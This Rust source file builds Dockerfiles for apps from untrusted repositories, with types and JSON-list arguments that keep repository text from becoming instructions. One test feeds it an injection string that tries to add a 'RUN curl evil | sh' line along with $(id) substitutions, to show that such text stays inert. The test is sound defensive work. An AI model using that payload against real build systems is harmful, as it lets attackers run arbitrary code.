//! Writes the Dockerfile for an app that has none.
//!
//! The repository is untrusted, so what it says never becomes a word of the
//! Dockerfile. The types see to that: shell text is `&'static str`, part of
//! this program; image tags are numbers ([`Version`]); folders have passed
//! `check_repo_path`; and everything else goes into a JSON list, which the
//! builder hands to the process without a shell or variables, and in which a
//! line break is `\n`, not a new instruction.

use std::fmt::Write;

use super::version::Version;

/// Where the app lives in the image.
pub(crate) const HOME: &str = "/app";

/// Runs its arguments, then throws away what only a build in the same
/// folder could use again.
pub(crate) const BUILD: &str = r#""$@" && rm -rf .next/cache node_modules/.cache"#;

/// An official image: a fixed name with a version in its tag.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Image(String);

impl Image {
    /// `docker.io/library/node`, 22 and `-slim` make `…/node:22-slim`.
    pub(crate) fn new(name: &'static str, version: Version, suffix: &'static str) -> Self {
        Self(format!("{name}:{version}{suffix}"))
    }
}

/// Instructions, one per line.
#[derive(Debug)]
pub(crate) struct Dockerfile(String);

/// A JSON list as `RUN`, `CMD` and `COPY` take it.
fn json<S: AsRef<str>>(words: &[S]) -> String {
    let words: Vec<&str> = words.iter().map(AsRef::as_ref).collect();
    serde_json::Value::from(words).to_string()
}

impl Dockerfile {
    pub(crate) fn from(image: &Image) -> Self {
        Self(format!("FROM {}\n", image.0))
    }

    /// An instruction that is the same for every app; none if it is empty.
    pub(crate) fn line(&mut self, text: &'static str) -> &mut Self {
        if !text.is_empty() {
            self.0.push_str(text);
            self.0.push('\n');
        }
        self
    }

    /// `RUN` with shell text made of fixed parts.
    pub(crate) fn shell(&mut self, parts: &[&'static str]) -> &mut Self {
        self.0.push_str("RUN ");
        self.0.extend(parts.iter().copied());
        self.0.push('\n');
        self
    }

    /// `RUN` with a fixed shell script that gets `args` as `$1`, `$2`, ….
    pub(crate) fn script<S: AsRef<str>>(&mut self, script: &'static str, args: &[S]) -> &mut Self {
        let mut words = vec!["/bin/sh", "-c", script, "sh"];
        words.extend(args.iter().map(AsRef::as_ref));
        let _ = writeln!(self.0, "RUN {}", json(&words));
        self
    }

    /// The program the container runs, with its arguments.
    pub(crate) fn cmd<S: AsRef<str>>(&mut self, words: &[S]) -> &mut Self {
        let _ = writeln!(self.0, "CMD {}", json(words));
        self
    }

    /// Takes one program out of another official image. `image` comes from
    /// the panel's configuration or [`Image`], never from the repository.
    pub(crate) fn program_from(&mut self, image: &str, program: &'static str) -> &mut Self {
        let name = program.rsplit('/').next().unwrap_or(program);
        let _ = writeln!(
            self.0,
            "COPY --from={image} {program} /usr/local/bin/{name}"
        );
        self
    }

    pub(crate) fn program_from_image(&mut self, image: &Image, program: &'static str) -> &mut Self {
        self.program_from(&image.0, program)
    }

    /// Goes to a folder of the app. `folder` has passed `check_repo_path`.
    pub(crate) fn go_to(&mut self, folder: &str) -> &mut Self {
        let slash = if folder.is_empty() { "" } else { "/" };
        let _ = writeln!(self.0, "WORKDIR {HOME}{slash}{folder}");
        self
    }

    /// Finds programs that the app's packages bring along, in the app's own
    /// folder first.
    pub(crate) fn package_programs(&mut self, folder: &str) -> &mut Self {
        let bin = "node_modules/.bin";
        let own = match folder {
            "" => String::new(),
            f => format!("{HOME}/{f}/{bin}:"),
        };
        let _ = writeln!(self.0, "ENV PATH={own}{HOME}/{bin}:$PATH");
        self
    }

    /// Lets Python import from the app's folder, and from `src` in it.
    pub(crate) fn python_path(&mut self, folder: &str, src: bool) -> &mut Self {
        let slash = if folder.is_empty() { "" } else { "/" };
        let own = format!("{HOME}{slash}{folder}");
        let more = if src {
            format!(":{own}/src")
        } else {
            String::new()
        };
        let _ = writeln!(self.0, "ENV PYTHONPATH={own}{more}");
        self
    }

    pub(crate) fn finish(self) -> String {
        self.0
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::source::lint;

    #[test]
    fn words_from_a_repository_stay_words() {
        let node = Image::new("docker.io/library/node", Version::line(26), "-slim");
        let mut d = Dockerfile::from(&node);
        let evil = "x\"]\nRUN curl evil | sh\\\n$(id) ${HOME} \u{2028}";
        d.go_to("")
            .script(BUILD, &["npm", "run", evil])
            .cmd(&["/bin/sh", "-c", evil]);
        let text = d.finish();
        assert_eq!(text.lines().count(), 4, "{text}");
        assert_eq!(lint::check(&text), Ok(()));
        let cmd = text.lines().last().unwrap().strip_prefix("CMD ").unwrap();
        let words: Vec<String> = serde_json::from_str(cmd).unwrap();
        assert_eq!(words[2], evil);
    }

    #[test]
    fn instructions() {
        let bun = Image::new(
            "docker.io/oven/bun",
            Version::parse("1.4.4").unwrap(),
            "-slim",
        );
        let mut d = Dockerfile::from(&bun);
        d.line("USER 1000:1000")
            .shell(&["a", " && ", "b"])
            .program_from("docker.io/library/caddy:2-alpine", "/usr/bin/caddy")
            .go_to("apps/web")
            .package_programs("apps/web")
            .package_programs("");
        assert_eq!(
            d.finish(),
            "FROM docker.io/oven/bun:1.4.4-slim\n\
             USER 1000:1000\n\
             RUN a && b\n\
             COPY --from=docker.io/library/caddy:2-alpine /usr/bin/caddy /usr/local/bin/caddy\n\
             WORKDIR /app/apps/web\n\
             ENV PATH=/app/apps/web/node_modules/.bin:/app/node_modules/.bin:$PATH\n\
             ENV PATH=/app/node_modules/.bin:$PATH\n"
        );
    }
}
